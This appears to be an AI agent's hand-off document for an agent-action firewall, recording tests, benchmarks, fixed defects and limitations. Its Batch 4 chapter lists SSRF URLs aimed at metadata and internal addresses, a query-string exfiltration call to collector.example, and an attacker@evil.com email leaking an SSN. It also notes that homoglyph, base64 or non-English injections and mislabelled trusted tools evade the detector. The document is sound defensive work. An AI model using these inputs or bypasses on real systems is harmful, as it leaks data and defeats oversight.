# HANDOFF.md — Agentic Intent Firewall (AIF) enforcement core

**State at hand-off:** **Batch 5 COMPLETE: final validation, documentation and release packaging** (see `BATCH5_RELEASE_REPORT.md` and the "Batch 5 record" chapter). No next batch has been started; the recommended next phase is 5-G. Batch 5 changed documentation and packaging files only.
**Deliverable:** `aif-enforcement-core-final.zip` (this tree; sha256 in `SHA256SUMS-final.txt`). Earlier, unchanged: `aif-enforcement-core-batch4-candidate.zip` (the Batch 5 starting checkpoint), `aif-enforcement-core-batch3.zip`, `aif-enforcement-core-batch2.1-closed.zip`, `aif-enforcement-core-batch2.1.zip`, `aif-enforcement-core-batch2.zip`, `aif-enforcement-core-batch1.zip`, `aif-enforcement-core.zip`, `aif-wip-batch2-UNVERIFIED.zip` (quarantined, do not merge).
**Rule from the owner:** work in numbered batches; do exactly the current batch; no dashboard or external integrations until a batch says so.
**Integration with the owner's own repository has never been possible**: no repository was ever uploaded (`/mnt/user-data/uploads` held only the directive text). This package is standalone. Do not claim to have mapped or integrated an existing application.

**Newer than this document (2026-12-23):** agents no longer use long-lived keys. Where a chapter below says "agent key" or `aifk.`, read `docs/platform/CREDENTIALS.md`: a one-time ticket, a five-minute credential, a signed proof per request. The chapters are kept as history. Current state: `PROJECT_STATE.md`.

---------------------------------------------------------------------------------------------------

## Batch 5 record (final validation, documentation and release packaging). Every earlier chapter below still applies; Batch 5 changed no source code, test, migration or dependency.

**Release state:** `aif-enforcement-core-final.zip` is the release archive of this tree (its sha256 is recorded outside the archive, in `SHA256SUMS-final.txt` and the delivery message, because an archive cannot contain its own hash). Verified by clean extraction (5-D). **It is not a production release:** no real integrations exist, nothing has been independently reviewed, and no compliance, complete security or production readiness is claimed. The completion report is `BATCH5_RELEASE_REPORT.md`.

### 5-A Starting checkpoint (verified before any change)
- `/mnt/user-data/outputs/aif-enforcement-core-batch4-candidate.zip` existed; sha256 `87034f395488956d1599fa84c3595ee29ace1b8e72a5ab982158fc4c4081e1bd`, exactly as expected. Made read-only; never modified. Extracted into fresh directories (one kept pristine for the baseline, one as the working copy); the extraction is byte-identical to the Batch 4 fresh-extraction tree.
- HANDOFF.md (Batch 4 record) and `BATCH4_SECURITY_VALIDATION_REPORT.md` read. Source, tests and migrations intact: 51/51 section-16 checksums, migration checksums 1-5 unchanged.
- Baseline (4-I step 2) on the pristine extraction after `npm ci`: every check passed; see the Baseline column of the table in 5-C (316/316 ×3, 67/67 ×2, 51/51 checksums, 0-of-6 reproductions, 98 mutants caught, no survivor).

### 5-B Changes relative to the Batch 4 candidate (documentation and packaging only)
| File | Change |
|---|---|
| `README.md` | rewritten by topic as the owner's Batch 5 prompt lists: architecture and flow, security boundaries and trust assumptions, installation, Node requirements, configuration, SQLite and migrations, test/type-check/benchmark commands, HTTP endpoints and authentication, admin auth/RBAC/tenant isolation, approval/execution/audit behavior, limitations and risks, not implemented, build history. Benchmark figures replaced by the Batch 5 measurements. The Batch 1-4 narrative it used to hold is in this HANDOFF and the batch reports |
| `.env.example` (new) | safe configuration template: every variable the server and CLI read, placeholder paths only, `AIF_SIGNING_KEY` left unset, instructions for a 0600 key file |
| `.gitignore` (new) | keeps `node_modules`, `.env`, databases (except the test fixtures), logs, keys and certificates out of version control |
| `HANDOFF.md` | this chapter; header; 4-I marked done; section 16 resume instructions for the next phase |
| `BATCH5_RELEASE_REPORT.md` (new) | completion report |

Everything else (`src/`, `test/`, `bench/`, `repro/`, `package.json`, `package-lock.json`, `tsconfig.json`, the earlier reports) is byte-identical to the Batch 4 candidate (verified by a recursive diff, 5-D). No test was added: no defect was found, so no regression test was needed; no test was removed, skipped, weakened or rewritten.

### 5-C Final validation (full battery on a clean extraction of the staging ZIP)
Battery script `battery.sh` (evidence archive), run on a clean extraction of `aif-batch5-staging.zip` (sha256 `3ee9d449a1da6d3453bb517e8cf89ab0a6ddce617f70783d96ac230a38b4842c`; identical to the final archive except for the documentation that records these results). Environment: Node 22.23.4, npm 10.9.9, SQLite 3.53.4, linux/x64, 2 vCPU Intel Xeon @ 2.10 GHz, 8 GB RAM, cloud VM, databases in `/tmp`, nothing else running, clean extraction of the release staging ZIP. Every log is in the evidence archive (`logs/baseline/`, `logs/stage/`).

| Command (on a clean extraction, after `npm ci`; `AIF_ANCHOR_DIR=$(mktemp -d)`) | Baseline (Batch 4 candidate, before any change) | Final validation (release staging ZIP) |
|---|---|---|
| `npm ci` | exit 0 | exit 0, 0 vulnerabilities |
| `npx tsc --noEmit` (strict) | exit 0 | exit 0 |
| `npm test` ×3 | 316/316 ×3 | 316/316 ×3 |
| `npm run test:sqlite` ×2 | 67/67 ×2 | 67/67 ×2 |
| `sha256sum -c` of the section-16 list | 51/51 OK | 51/51 OK |
| migration checksums 1-5 | unchanged | unchanged |
| `node repro/batch1-repro.ts .` (memory; SQLite) | 0 of 6; 0 of 6 | 0 of 6; 0 of 6 |
| `node --no-warnings repro/batch2-repro.ts` (restart evidence) | SQLite keeps agent, taint, approval, ledger, spend, audit; duplicate retry `DUPLICATE_OPERATION`, replay `TOKEN_REPLAYED` (memory forgets everything) | same |
| `node --no-warnings repro/batch2_1-repro.ts .` | 0 of 6 | 0 of 6 |
| `node --no-warnings repro/d5-repro.ts . 8 20 db` | 0/20 rounds, 0/160 opens | 0/20 rounds, 0/160 opens |
| `test/security/concurrency.test.ts` ×3 (4-process kill -9 chaos, races) | 4/4 ×3 | 4/4 ×3 |
| `test/security/failure.test.ts` ×3 | 15/15 ×3 | 15/15 ×3 |
| `test/security/authz.test.ts` ×3 | 12/12 ×3 | 12/12 ×3 |
| `test/security/input-ai.test.ts` ×3 | 15/15 ×3 | 15/15 ×3 |
| `test/http/multiprocess` ×3 / `restore` ×2 / `execution` ×2 / `loginload` ×2 | 7/7, 3/3, 18/18, 5/5 | 7/7, 3/3, 18/18, 5/5 |
| `test/sqlite/multiprocess` ×3 / `crash` ×3 / `rollback-multiprocess` ×2 / `persistence` ×3 / `migrations` ×2 / `init` ×2 | 10/10, 5/5, 5/5, 15/15, 6/6, 9/9 | 10/10, 5/5, 5/5, 15/15, 6/6, 9/9 |
| `python3 repro/mutation-check.py` | 10 caught, 0 survived | 10 caught, 0 survived |
| `python3 repro/mutation-check-sqlite.py` (incl. deterministic-only pass) | 43 caught, 0 survived | 43 caught, 0 survived |
| `python3 repro/mutation-check-http.py` | 29 caught, 0 survived | 29 caught, 0 survived |
| `python3 repro/mutation-check-batch4.py` | 16 caught, 0 survived | 16 caught, 0 survived |
| benchmarks (`bench.ts`, `bench-sqlite.ts`, `bench-http.ts`, `bench-password.ts`) | exit 0 | exit 0 (figures: README section 5) |
| documented-setup smoke test (`smoke.sh`, evidence archive) | — | pass (see below) |
| stray worker processes afterwards | none | none |

**Documented-setup smoke test** (`smoke.sh` in the evidence archive; temporary directories, synthetic password): copies `.env.example` with temporary paths, generates a 0600 key file, `node --env-file=.env src/cli.ts bootstrap`, starts `src/server-main.ts`, then: health 200; login as SUPER_ADMIN; wrong password 401; session OK; no token 401; status OK; audit verify OK; SIGTERM → server exit 0; **restart** → the earlier token is still valid, login works, both `auth.login.succeeded` audit entries persisted; logout → token refused (401); `cli.ts verify` exit 0; `backup` + `verify --allow-stale` exit 0; the password and the token secret occur 0 times in the database, the backup (including its -wal/-shm) and both server logs; database, anchor and backup files 0600, anchor directory 0700.

**Benchmarks** (same run; not representative of production hardware or storage):

| Path | p50 | p99 | throughput |
|---|---|---|---|
| in-process memory: authorize only (read), `bench.ts`, 20,000 calls | 0.051 ms | 0.208 ms | 13,684/s |
| in-process memory: authorize + token verify + adapter | 0.091 ms | 0.316 ms | 8,132/s |
| engine, SQLite `:memory:`: full-path refund (`bench-sqlite.ts`) | 0.405 ms | 1.314 ms | 2,205/s |
| engine, SQLite file `NORMAL`: full-path refund | 3.538 ms | 15.673 ms | 233/s |
| engine, SQLite file `FULL` (default): authorize only (read) | 2.250 ms | 6.655 ms | 398/s |
| engine, SQLite file `FULL`: full-path read / refund | 5.522 / 4.720 ms | 14.768 / 16.905 ms | 157 / 197/s |
| engine, SQLite `FULL`, 1 / 2 / 4 processes on one file (full-path reads, total) | | | 133 / 141 / 173/s |
| HTTP, memory: `POST /v1/agent/submit` refund (`bench-http.ts`, keep-alive, loopback) | 0.71 ms | 3.13 ms | 1,152/s |
| HTTP, SQLite `FULL`: `POST /v1/agent/submit` refund | 5.72 ms | 16.64 ms | 154/s |
| HTTP: `GET /v1/health` memory / SQLite | 0.28 / 0.47 ms | 1.21 / 0.76 ms | 2,929 / 2,007/s |
| Argon2id verify (m=19,456 KiB, t=2, p=1), one worker thread (`bench-password.ts`) | 239 ms | (p95 254 ms) | 4.45/s with 16 concurrent; event-loop max lag 5.0 ms (66.9 ms if run on the main thread) |

Writes are serialized: more processes add contention, not throughput. Expect up to ~2x run-to-run noise on a shared VM; measure on the real disk before relying on any figure. The <50 ms decision-path target is met in this sandbox.

**Failures:** none in either battery. No flaky run was observed. No fix was needed, so no regression test was added.

### 5-D Clean-extraction verification of the final ZIP
`aif-enforcement-core-final.zip` was extracted into an empty directory and verified there (logs `logs/final/` in the evidence archive): `npm ci` from the lockfile exit 0; `scan.sh` on the archive and its extraction: every required file present, no prohibited path, the only secret-like strings are the synthetic fixture keys (5-E); `npx tsc --noEmit` exit 0; `npm test` 316/316; `npm run test:sqlite` 67/67; section-16 checksums 51/51 OK; migration checksums 1-5 unchanged; persistence and recovery after restart: `test/sqlite/persistence.test.ts` 15/15, `test/sqlite/crash.test.ts` 5/5, `test/sqlite/migrations.test.ts` 6/6, `test/http/restore.test.ts` 3/3, `repro/batch2-repro.ts` (SQLite keeps everything, memory forgets); the documented-setup smoke test passed again; a recursive diff against the extracted staging ZIP shows exactly `README.md` and `HANDOFF.md` differing (results filled in) and `BATCH5_RELEASE_REPORT.md` added. The archive's sha256 is in `SHA256SUMS-final.txt`.

### 5-E Release contents, exclusions and the secrets scan
- **Included:** complete source (`src/`, 37 files), all tests (`test/`: 30 test files plus helpers, workers and the two synthetic fixture databases), migrations (in `src/sqlite/migrations.ts`), benchmarks (`bench/`), reproductions and mutation scripts (`repro/`), `package.json`, `package-lock.json`, `tsconfig.json`, `.env.example`, `.gitignore`, `README.md`, `HANDOFF.md`, the Batch 2-5 reports.
- **Excluded:** `node_modules`, `.git` (none exists), `.env` files other than the template, databases other than the test fixtures, logs, temporary files, keys and certificates (checked by `scan.sh` on the archive listing: no prohibited path).
- **Secrets scan** (`scan.sh`: private-key blocks, cloud/API key formats, AIF token formats, `.env` assignments): the only hits are the two `apiKey` values in `test/fixtures/*/fixture.json`. They are **synthetic test credentials**, valid only against the synthetic fixture databases next to them, which are signed with the public test key `test-signing-key-0123456789abcdef` (also in `test/helpers.ts`). They are checksum-pinned test data, needed by the migration-upgrade tests, and protect nothing real. `.env.example` sets no key or password. No real credential, key or password is in the archive.
- **No `LICENSE` file:** none was ever provided; the owner must choose one before distributing the code.

### 5-F What the results do and do not show
- **Passed (executed here):** every test and check listed in 5-C and 5-D.
- **Tested only with mocks and synthetic data:** every adapter call (payments, email, CRM, HTTP fetch) runs against `SimulatedAdapter` or test doubles; providers' idempotency (mock modes A/B); prompt-injection and malicious tool output (synthetic text); multi-process behavior on one host and one local disk.
- **Not tested:** real providers; MCP response poisoning, malicious MCP servers, tool poisoning (no MCP adapter); DNS-based SSRF, rebinding, redirects; TLS and reverse proxy; multi-host; PostgreSQL; power loss; the LLM intent judge; large-scale DoS; coverage-guided fuzzing; timing side channels; other Node versions or operating systems.
- **Unverified assumptions:** protected systems accept credentials only from AIF adapters (network isolation is a deployment duty); the tool catalog labels untrusted-output tools correctly; operators keep the anchor directory and the signing key out of attackers' reach and never restore the anchor with the database; administrators check the provider before resolving an UNKNOWN execution (D-2); `@noble/hashes` Argon2 is correct and side-channel safe beyond the known-answer tests; `node:sqlite` (experimental) behaves the same on the deployment Node version; `synchronous=FULL` survives power loss as SQLite documents.
- **Known vulnerabilities and limitations:** README section 9 and HANDOFF 4-F, 3-M (unchanged in Batch 5).

### 5-G Recommended next phase (a recommendation; the owner decides)
1. **Independent security review** of the enforcement core, the HTTP API and the SQLite layer, before any real money or data flows through it.
2. **Deployment hardening, tested:** TLS-terminating reverse proxy in front of `server-main.ts` (with `AIF_TRUST_PROXY`), key management (file permissions, rotation procedure), backup/restore drill on the target host, re-measurement on the production disk.
3. **One real integration in a provider sandbox** through the adapter contract, with provider-side idempotency keys (the only real mitigation of D-2), plus a DNS-resolving, address-pinning, no-redirect HTTP adapter (closes the DNS-based SSRF gap).
4. Only then the dashboard (it must add CSRF protection if it uses cookies) and further integrations (MCP last, with its own threat model and tests).
Each as its own numbered batch, starting from `aif-enforcement-core-final.zip`.

### 5-H Mistakes and corrections during Batch 5 (honesty log)
- **README draft from memory:** my first draft described the contents of migrations 1-3 wrongly (e.g. "constraints and triggers" for migration 3). Corrected against `src/sqlite/migrations.ts` before any packaging; also the loop-detection wording (5 identical calls *within a minute*).
- **Smoke-test script:** its first secret check only searched the main database file (the WAL could hold data) and recorded the exit code of `head` instead of `verify --allow-stale`. Both fixed before the staging run.
- **Batch 4 delivery wording:** the Batch 4 report said "HANDOFF.md (copies)" while the copy in the outputs folder is named `HANDOFF-batch4.md` (to keep the Batch 3 `HANDOFF.md` unchanged). Noted here; the Batch 4 files are not modified.
- **Final-ZIP smoke test, first run:** the verification script had exported a test `AIF_ANCHOR_DIR` before calling the smoke test, and `node --env-file` does not override variables already set in the environment, so the server used that directory instead of the one in `.env` (the anchor file was missing from the `.env` directory at the end; everything else passed). Not a product defect; the smoke script now clears every `AIF_*` variable first and checks where the anchor was written, README section 3 now warns about this Node rule, and the final ZIP was rebuilt and re-verified (the logs of the first run are kept in `logs/final-run1/`).
- No code or test defect was found in Batch 5.

---------------------------------------------------------------------------------------------------

## Batch 4 record (security validation and integration testing). The Batch 3, Batch 2.1 closure, Batch 2.1 and Batch 2 chapters below still apply except where this chapter says otherwise.

**Plan change, by the owner.** Section 3-O (written at the end of Batch 3) planned the dashboard as Batch 4. The owner's Batch 4 prompt redefined it: **Batch 4 = security validation and integration testing; Batch 5 = packaging and verification of the Batch 4 candidate.** The dashboard is not scheduled in any batch so far. This chapter follows the owner's prompt; 3-O's dashboard plan is kept below only for the record.

**Scope delivered:** adversarial tests of concurrency, replay, failure and recovery, authorization and tenant isolation, and input/AI-specific attacks; six defects found, reproduced and fixed (B4-F1..F6), each with a regression test that fails on the Batch 3 code; documented limitations, each pinned by a `LIMITATION` assertion. **Not in this batch:** new features, dashboard, real integrations, MCP adapters, PostgreSQL, new migrations, new dependencies. The completion report is `BATCH4_SECURITY_VALIDATION_REPORT.md`.

### 4-A Starting checkpoint (reproduced before any change)
- `aif-enforcement-core-batch3.zip`, sha256 `afe45f4fbc4ac07ca574858d0a12c4d5a8878d481fc7c65125d058c0f388d37d` (made read-only in the outputs folder; not modified). Extracted into an empty directory, `npm ci`, Node 22.23.4, npm 10.9.9, TypeScript 5.9.3, linux/x64, 2 vCPU.
- 3-O step 2, exactly as expected: `tsc --noEmit` exit 0; `npm test` 270/270; `npm run test:sqlite` 67/67; section-16 checksums 45/45 OK; `batch1-repro` 0 of 6 (memory and SQLite); `batch2_1-repro` 0 of 6; `d5-repro . 8 20 db` 0/20 rounds, 0/160 opens failed; `mutation-check.py`, `mutation-check-sqlite.py`, `mutation-check-http.py`: none survived.

### 4-B Implementation changes (5 source files; every other source file, every migration and every Batch 1-3 test file is byte-identical to Batch 3)
| File | Change | Defect |
|---|---|---|
| `src/dlp.ts` | SSRF guard: strips trailing dots from the host before the internal-name checks; refuses an empty host; new `groups6`/`privateV6` decode every IPv6 literal (`::`, `::1`, `fc00::/7`, `fe80::/10`, `fec0::/10`, `ff00::/8`, IPv4-mapped and IPv4-compatible, NAT64 `64:ff9b::/96` with a private embedded IPv4 and `64:ff9b:1::/48`, 6to4 `2002::/16` with a private embedded IPv4, Teredo `2001::/32`, documentation `2001:db8::/32`); IPv4 adds `198.18.0.0/15`, `192.0.0.0/24`, `192.0.2.0/24`, `198.51.100.0/24`, `203.0.113.0/24` | F1 |
| `src/gateway.ts` | `destinationDomains()` splits a destination field into all its recipients (`,` `;` whitespace, `Name <addr>`); `destinationExternal` is true if ANY recipient is outside the trusted domains | F2 |
| `src/gateway.ts` | `watchLateResult()`: a late adapter success on an execution already resolved FAILED re-reserves the amount (no limit check: it already happened), appends `execution.late_result_conflict` and raises a high incident `EXECUTION_RESOLUTION_CONFLICT`; a late success on an execution resolved SUCCEEDED is audited as confirmation; one atomic transaction | F4 |
| `src/gateway.ts` | `MAX_AMOUNT = 9_000_000_000_000` (9e12 currency units = 9e18 micro-units, below 2^63); a larger amount is refused in argument validation, identically on both backends | F6 |
| `src/policy.ts` | two default rules: `tainted-network-approval` (network calls in a tainted session need approval) and `tainted-disclose-external-approval` (messages to external recipients in a tainted session need approval) | F3 |
| `src/sqlite/stores.ts` | `spentToday` reads `CAST(micro AS REAL)`: a daily total above 2^53 micro-units no longer throws | F6 |
| `src/http/server.ts` | `POST /v1/approvals/:id/revoke` looks the approval up in the caller's organization first: another tenant's or a nonexistent id is 404 (was 409) | F5 |

**Deployment note for F3:** `defaultRules()` is a starting set that operators publish themselves. An organization that already published a policy is NOT changed by this batch; it must publish a new version containing the two rules (or equivalent rules) to get the F3 protection.

**New files:** `test/security/concurrency.test.ts` (4 tests), `test/security/failure.test.ts` (15), `test/security/authz.test.ts` (12), `test/security/input-ai.test.ts` (15), `test/workers/chaos-worker.ts`, `repro/mutation-check-batch4.py` (16 mutants B1-B16). Total `npm test`: 270 + 46 = **316**. `test:sqlite` is unchanged (67): the new tests run both backends themselves where it matters.

### 4-C Defects found, reproduced and fixed
Each regression test is tagged with its defect id in the test title. "Before" = the new tests run against the Batch 3 source (logs in the evidence archive, `defects/`).

| Id | Severity | Defect (Batch 3 behavior) | Reproduction | Fix | Regression test (fails on Batch 3) | Mutants |
|---|---|---|---|---|---|---|
| **F1** | high | The SSRF guard let internal targets through: `https://localhost./`, `https://metadata.google.internal./...`, `https://[::127.0.0.1]/`, `https://[64:ff9b::a9fe:a9fe]/` (NAT64 of the cloud metadata address), `https://[2002:a9fe:a9fe::1]/` (6to4), site-local `fec0::/10` and multicast `ff00::/8`, and the reserved IPv4 ranges `198.18/15`, `192.0.0/24` and the documentation ranges. `fetch_url` reached the adapter with them | `isSafeUrl(u).ok === true` for each URL in the test matrix; through the engine `fetch_url` executed | 4-B `src/dlp.ts` | `[B4-F1] SSRF guard ...`, `[B4-F1] SSRF through the engine ...` | B1-B4 |
| **F2** | medium | A destination with several recipients (`attacker@evil.com,ops@acme.com`, `;`, whitespace, newline, `Name <addr>`) was classified by its LAST domain only: an external recipient hidden in a list was treated as internal, so a policy that trusts internal PII mail sent PII outside without approval | `send_email` with `to: 'attacker@evil.com,ops@acme.com'` and an SSN in the body executed under an "internal PII is fine" policy | 4-B `destinationDomains` | `[B4-F2] DLP destination ...` | B5 |
| **F3** | medium-high | After untrusted content, a session whose injection the regex detector missed (homoglyphs; see 4-F) could still send data out: `fetch_url` with data in the query string executed, and an email to an external recipient was held only by the additive risk score, not by a rule | ingest a homoglyph injection (`suspected: false`, session tainted), then `fetch_url('https://collector.example/?d=...')` executed | 4-B two default rules | `[B4-F3] a session that consumed untrusted content ...` | B6, B7 |
| **F4** | high | Recovery: an execution ended UNKNOWN (timeout); an administrator resolved it FAILED (the reservation was released); the provider's success then arrived late and was silently discarded: no audit entry, no incident, and the released spend let the agent exceed its daily limit | `[B4-F4]` test: refund 80 of 100 times out, resolved FAILED, late success arrives; Batch 3: the probe `f4-probe-on-batch3.log` (evidence archive) shows `spentToday = 0`, 0 `late_result_conflict` and 0 `late_result` entries after the late success, then a second refund of 80 `EXECUTED`: 160 paid against a daily limit of 100. A late success after a SUCCEEDED resolution was not audited either | 4-B `watchLateResult` | `[B4-F4][memory]`, `[B4-F4][sqlite]`, `late success after a SUCCEEDED reconciliation` (both), `uncontested late success` (both) | B8, B9, B14 |
| **F5** | low | `POST /v1/approvals/:id/revoke` answered 409 INVALID_STATE for another organization's or a nonexistent approval, while every other route answers 404. No data was disclosed and nothing changed, but the answer differed from the uniform "not found" | `authz` test: revoke with another tenant's approval id: 409 | 4-B `src/http/server.ts` | `[B4-F5][memory\|sqlite] another organization's ... "not yours" looks exactly like "does not exist"` | B10 |
| **F6** | low-medium | (a) An absurd amount (e.g. 1e16) with no amount cap: the memory backend executed it; SQLite failed closed with an opaque internal error (micro-units beyond 2^63). (b) Once an agent's daily total passed 2^53 micro-units, `node:sqlite` threw on reading it and every later decision for that agent failed closed | `[B4-F6]` tests | 4-B `MAX_AMOUNT`, `CAST(micro AS REAL)` | `[B4-F6] an amount the ledger cannot represent ...`, `[B4-F6][sqlite] an agent whose daily spend passed 2^53 ...` | B11, B12 |

No other defect was confirmed. Probes that found correct behavior (no defect): another agent's session is refused (`SESSION_INVALID`); resolving an execution still in flight is refused (`INVALID_STATE`); audit arguments are redacted (`o***@acme.com`, `[SSN]`, `[API_SECRET]`).

### 4-D Security scenarios tested and exact results
Results of the staging battery on a clean extraction (4-H). Every number below was produced by a run whose log is in the evidence archive.

**1. Concurrency, replay, duplicate execution (`test/security/concurrency.test.ts`, plus the existing Batch 2/3 multi-process suites re-run):**
- **Chaos:** 4 OS processes on one SQLite database, 120 random operations each (refunds under a shared pool of 25 idempotency keys, daily limit 400, 1 in 10 reusing a key with other arguments; two concurrent `execute` calls with the same token; replays of held tokens, also across processes; use of 4 pre-approved approvals of 150 each; 6 % of provider calls answering after the timeout), 1-2 processes killed with `kill -9` at random moments, 3 rounds. After each round an invariant audit reads the database directly: daily spend equals the sum of non-FAILED reservations and stays within the limit; at most one execution per idempotency key and per approval; each CONSUMED approval has exactly one execution; every provider call belongs to a known execution that is not FAILED, and no execution was sent to the provider twice; only legal state transitions; `verifyDatabase` OK. The test also requires that a process really was killed, that money actually moved, and that `DUPLICATE_OPERATION`, `DAILY_SPEND_LIMIT` and `IDEMPOTENCY_KEY_REUSE` conflicts actually occurred. **Result: 9 rounds over 3 separate runs of the file (each run 3 rounds), every invariant held, 0 violations.** Per round: 1 or 2 processes killed; 101-151 executions; 16-24 provider calls; daily spend 399-400 of the 400 limit (never above); end states only SUCCEEDED, UNKNOWN (1-3 per round, from killed or late answers, reservation kept) and PENDING (an authorization whose holder was killed).
- **Kill switch and agent revocation races over HTTP:** 3 server processes, 40 executions fired while the kill switch (or the agent revocation) is committed in one process: no execution's `started_at` is after the commit; every attempt is either executed or refused; the provider ledger equals the executions AIF began. **Result:** 3 of 3 runs of the file passed (kill switch and agent revocation tests each time); 0 executions started after the commit.
- **Approval revoke vs consume:** 10 rounds, one process revokes an approved approval while two others submit with it: either REVOKED and nothing paid (revoke 200), or CONSUMED and paid exactly once (revoke 409). **Result:** 3 of 3 runs passed, 10 rounds each.
- Existing guarantees re-run repeatedly (Batch 2/2.1/3 multi-process, crash, rollback, persistence, restore, HTTP execution): all passed every time: `test/http/multiprocess.test.ts` 7/7 ×3, `test/http/restore.test.ts` 3/3 ×2, `test/http/execution.test.ts` 18/18 ×2, `test/sqlite/multiprocess.test.ts` 10/10 ×3, `test/sqlite/crash.test.ts` 5/5 ×3, `test/sqlite/rollback-multiprocess.test.ts` 5/5 ×2, `test/sqlite/persistence.test.ts` 15/15 ×2, plus 3 full `npm test` runs.

**2. Timeout, failure and recovery (`test/security/failure.test.ts`, memory and SQLite):** deterministic failure injection with mock adapters:
- before the call: unconfigured integration, proven rejection (`AdapterRejected`): FAILED, reservation released, nothing retried;
- during the call: timeout, connection reset, invalid reply: UNKNOWN, reservation and idempotency key kept, identical retries refused (`UNRESOLVED_EXECUTION`);
- after external success but before AIF records it: a write failure while recording SUCCEEDED is recovered as UNKNOWN (never FAILED), the reservation stays, the retry is refused, the provider was called once;
- reconciliation atomicity: if releasing the reservation fails, the FAILED verdict is not recorded either (SQLite; memory: LIMITATION, no rollback);
- a database lock held by another process: enforcement fails closed with no adapter call and nothing half-written; after the lock the same request succeeds exactly once;
- late results: F4 (above); uncontested late success settles UNKNOWN as SUCCEEDED;
- process termination: the chaos test (kill -9 mid-run) and the existing `test/sqlite/crash.test.ts` (interrupted executions become UNKNOWN on restart, never FAILED);
- **AIF vs provider guarantees** (mock provider with a durable ledger): AIF never retries on its own and refuses retries while UNKNOWN; once a human resolves an execution FAILED, AIF allows the operation again by design. A provider that deduplicates on its own business key charged once (mode A); a provider without idempotency charged twice (mode B) — **AIF cannot prevent that (D-2)**.
- Result: 15/15, 3 isolated runs plus 3 full-suite runs.

**3. Authorization and tenant isolation (`test/security/authz.test.ts`, memory and SQLite):** role changes in the directory take effect on the next request of an existing session (both directions), and no API changes a role; approval manipulation (forged fields, re-decision, expired, revoked, consumed, another session's or agent's approval); mis-scoped, expired, revoked and rotated credentials (a read-only credential cannot write; a suspended agent authenticates but cannot act); another organization's audit records, agents, policies, approvals, executions and spend are unreachable and answer exactly like a nonexistent id (F5); every role lacking a permission is refused with the same message shape (`not permitted: <permission>`) and leaves no side effect; separation of duties holds for every credential of the requester. Result: 12/12, 2 isolated runs plus 3 full-suite runs.

**4. Input, integration and AI-specific (`test/security/input-ai.test.ts`):** SSRF matrix (F1) including the engine path; DLP destinations (F2); tainted exfiltration (F3); a detected injection marks the session, blocks state-changing and outbound actions, sends reads to approval, raises an incident, and the breaker suspends the agent; agent-supplied trust and authorization claims are ignored; malicious output of an `UNTRUSTED_EXTERNAL` tool taints the session and blocks the follow-up exfiltration; invalid integration responses (unparseable or invalid result of a side-effecting call is UNKNOWN; a read is FAILED; only `AdapterRejected` proves nothing happened); a result that cannot be serialized (cyclic, BigInt) ends UNKNOWN, never FAILED; unexpected parameters are refused before any adapter call; DLP (secrets never leave, PII to external needs approval); SQL injection through every free-text and identifier path is stored literally on SQLite (no extra rows, schema and hash chains intact); numeric edges (huge, `-0`, tiny amounts) and F6. Result: 15/15, 3 isolated runs plus 3 full-suite runs.

**5. Mutation testing.** `repro/mutation-check-batch4.py` breaks one fix or one guarantee at a time in a temporary copy and requires the named tests to fail. First development run: 15 of 16 caught; **B14 survived** (the late-result watcher ignoring every late success): the mutant's target list named only `failure.test.ts`, which had no test of an uncontested late success. The existing `test/executions.test.ts` covers it; I added `uncontested late success` to `failure.test.ts` (both backends) and added `test/executions.test.ts` to B14's targets. Final battery: **16 of 16 caught** (B14 now by 3 failing tests). The Batch 1-3 mutation scripts, unchanged, on the Batch 4 code: **none survived** (`mutation-check.py` 10/10 caught, `mutation-check-sqlite.py` 43/43 including the deterministic-only pass, `mutation-check-http.py` 29/29): every Batch 1-3 mutation pattern still exists in the Batch 4 code and is still caught.

### 4-E Untested integrations and scenarios (NOT protected as far as this package can show)
- **MCP:** no MCP adapter exists. **MCP response poisoning, malicious MCP servers and tool poisoning are untested and no protection is claimed.** The generic controls (tool catalog, argument schemas, taint of `UNTRUSTED_EXTERNAL` output, policy) would apply to an MCP adapter only if one were built to the adapter contract; that is unverified.
- **Real providers:** no real payment, email, CRM or HTTP adapter exists; every result here is against mock adapters. Downstream idempotency, refunds and reversals are the provider's guarantees, not AIF's.
- **DNS-based SSRF:** a public name resolving to a private address (`169.254.169.254.nip.io`), DNS rebinding and redirect chains. A real HTTP adapter must resolve, pin and refuse redirects; none exists.
- **TLS, reverse proxy, multi-host, PostgreSQL:** not tested (3-L).
- **LLM judge:** a hook only; no model was tested.
- **Denial of service at scale, fuzzing with a coverage-guided fuzzer, side channels (timing of 404 vs 403 beyond equal status/body):** not done.

### 4-F Remaining limitations and vulnerabilities (pinned by `LIMITATION` assertions where testable)
| Limitation | Impact | Where pinned |
|---|---|---|
| Injection detector is regex based: homoglyphs, spaced letters, base64 and non-English text are not detected | detection-only; containment relies on taint + policy (F3 closed the network/external-mail path) | `input-ai.test.ts` |
| Output of a tool labelled trusted is not inspected or tainted | a mislabelled tool is a full bypass of taint | `input-ai.test.ts` (malicious tool output) |
| DLP misses encoded or spaced-out PII | exfiltration of obfuscated PII to an untainted external recipient | `input-ai.test.ts` (DLP) |
| SSRF guard is syntactic (no DNS) | DNS-based SSRF | `input-ai.test.ts` (SSRF) |
| Amounts below one micro-unit round to zero | negligible values pass as zero spend | `input-ai.test.ts` (numeric edges) |
| Memory backend `tx()` has no rollback | partial state after an injected failure (memory only; documented since Batch 2) | `failure.test.ts` (atomicity) |
| **D-2: after a WRONG FAILED reconciliation, a non-idempotent provider can charge twice** | financial; AIF allows the retry by design after a FAILED verdict | `failure.test.ts` (provider guarantees) |
| F4 detection is in-process: a late success is seen only while the process that started the call runs; the execution record stays FAILED (the conflict lives in the audit chain and the incident) | if that process died, a wrong FAILED verdict stays undetected by AIF | documented |
| F3 adds approvals: every network call and external message in a tainted session now needs a human | more approvals for legitimate flows that read untrusted content | `input-ai.test.ts` (F3, the untainted session is unaffected) |
| The F3 rules apply only to policies published from the new `defaultRules()` | existing deployments keep the Batch 3 behavior until they publish | 4-B note |
| `MAX_AMOUNT` is a fixed engine bound | amounts above 9e12 units cannot be processed at all (fail safe) | `input-ai.test.ts` (F6) |
| All Batch 3 limitations (3-M) and earlier (2.2-G, 2.1-G, 13) | unchanged | — |

### 4-G Mistakes and corrections during Batch 4 (honesty log)
- **Test-authoring mistakes (tests only; the engine was right each time):** after a detected injection reads go to PENDING_APPROVAL (not EXECUTED) and the breaker suspends the agent; a refund of 5000 hit the amount cap before approval validation (changed to 500); a "mix of outcomes" assertion in the chaos test was replaced by assertions that the conflict types occurred; a 401 had to count as "refused" in the revocation race; the breaker suspended the agent during the approval race (the test now reinstates it through the API); amounts above 1000 are HIGH risk and need approval (the F6b test approves each payment); identical repeated arguments tripped loop detection (varied customer ids).
